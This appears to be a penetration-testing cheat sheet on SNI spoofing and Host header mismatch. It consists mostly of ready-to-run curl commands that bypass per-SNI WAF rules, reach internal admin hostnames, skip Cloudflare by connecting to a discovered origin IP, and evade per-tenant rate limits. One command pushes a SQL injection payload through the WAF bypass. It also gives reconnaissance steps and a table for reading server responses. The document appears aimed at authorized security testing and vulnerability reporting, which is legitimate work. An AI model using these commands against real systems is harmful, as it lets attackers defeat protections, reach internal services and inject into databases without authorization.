# SNI Spoofing and Host Header Bypass

## Overview

When TLS terminates at CDN/WAF (per-SNI rules) and HTTP routing happens at backend (per-Host), SNI/Host mismatch routes requests through wrong WAF rule set. Canonical primitive: `curl --connect-to`.

Common bypasses:
- WAF rules for `static.*` (no SQLi rules) + backend routes `api.*` by Host header
- Internal hostnames (`admin.internal`) not in DNS but in backend `server_name` allowlist
- Multi-tenant SaaS: SNI of tenant A, Host of tenant B, bypasses per-SNI rate limits

## Core Primitive

```bash
curl --connect-to <host>:<port>:<spoof_host>:<spoof_port> ...
```

TCP destination, TLS SNI, and HTTP Host are independently controllable.

## Variant 1: Per-SNI WAF Rule Bypass

`static.*` = no rules. `api.*` = full SQLi/XSS rules. Both on same edge IP, same wildcard cert.

```bash
curl --connect-to api.target.example.com:443:static.target.example.com:443 \
     -H "Host: api.target.example.com" \
     "https://api.target.example.com/v1/users?id=1' OR 1=1--"
```

Result: TCP + SNI = `static` (WAF applies static's rule set); HTTP Host = `api` (backend routes to API). SQLi bypasses WAF.

## Variant 2: Internal Hostname Reachability

```bash
curl --connect-to admin-internal.target.local:443:app.target.example.com:443 \
     -H "Host: admin-internal.target.local" \
     "https://admin-internal.target.local/admin/login"
```

TLS terminates on public app → edge forwards plaintext → backend reads `Host: admin-internal.target.local` → routes to admin app.

## Variant 3: Cloudflare Origin IP Bypass

Discover origin IP via DNS history, cert transparency (`crt.sh`), misconfigured subdomains. Connect directly:

```bash
curl --resolve target.example.com:443:<origin-ip> \
     -H "Host: target.example.com" \
     "https://target.example.com/..."
```

Skips Cloudflare entirely. Confirm by checking `cf-ray` header absence. Fails if origin enforces Cloudflare IP allowlist.

## Variant 4: Multi-Tenant Cross-Tenant Rate Limit Bypass

Tenant A rate-limited per-SNI, tenant B not:
```bash
curl --connect-to tenant-A.app.example.com:443:tenant-B.app.example.com:443 \
     -H "Host: tenant-A.app.example.com" \
     "https://tenant-A.app.example.com/api/heavy-endpoint"
```

## Variant 5: Probe for Mismatch Tolerance

```bash
curl -k --connect-to does-not-exist.example.com:443:target.example.com:443 \
     -H "Host: does-not-exist.example.com" \
     "https://does-not-exist.example.com/" -v
```

| Response | Meaning |
|----------|---------|
| `404` from backend | Backend served request — SNI/Host mismatch tolerated |
| `421 Misdirected Request` | HTTP/2 enforces alignment — bypass blocked |
| TLS handshake error | SNI enforced cryptographically — different cert per SNI |
| `400 Bad Request` from edge | Edge rejects mismatch |

## Reconnaissance

- Enumerate sibling hostnames sharing cert: cert transparency logs, `crt.sh`
- Test each as candidate SNI with target Host header
- Look for combination with fewest WAF rules

## Caido Workflow

Test bypass with `curl --connect-to` first. Once confirmed, port request payload back to Caido (Caido manages its own SNI; SNI-split step is recon only, not needed for replay of confirmed working payload).

## Key Takeaways

- `curl --connect-to <host>:<port>:<spoof_host>:<spoof_port>` is canonical SNI/Host split primitive.
- Per-SNI WAF rules + per-Host backend routing = most common condition for bypass.
- Origin IP + `--resolve` bypasses Cloudflare entirely — check `cf-ray` absence.
- HTTP/2 `421 Misdirected Request` indicates bypass is harder.
- Bypass is means; underlying vulnerability is report.
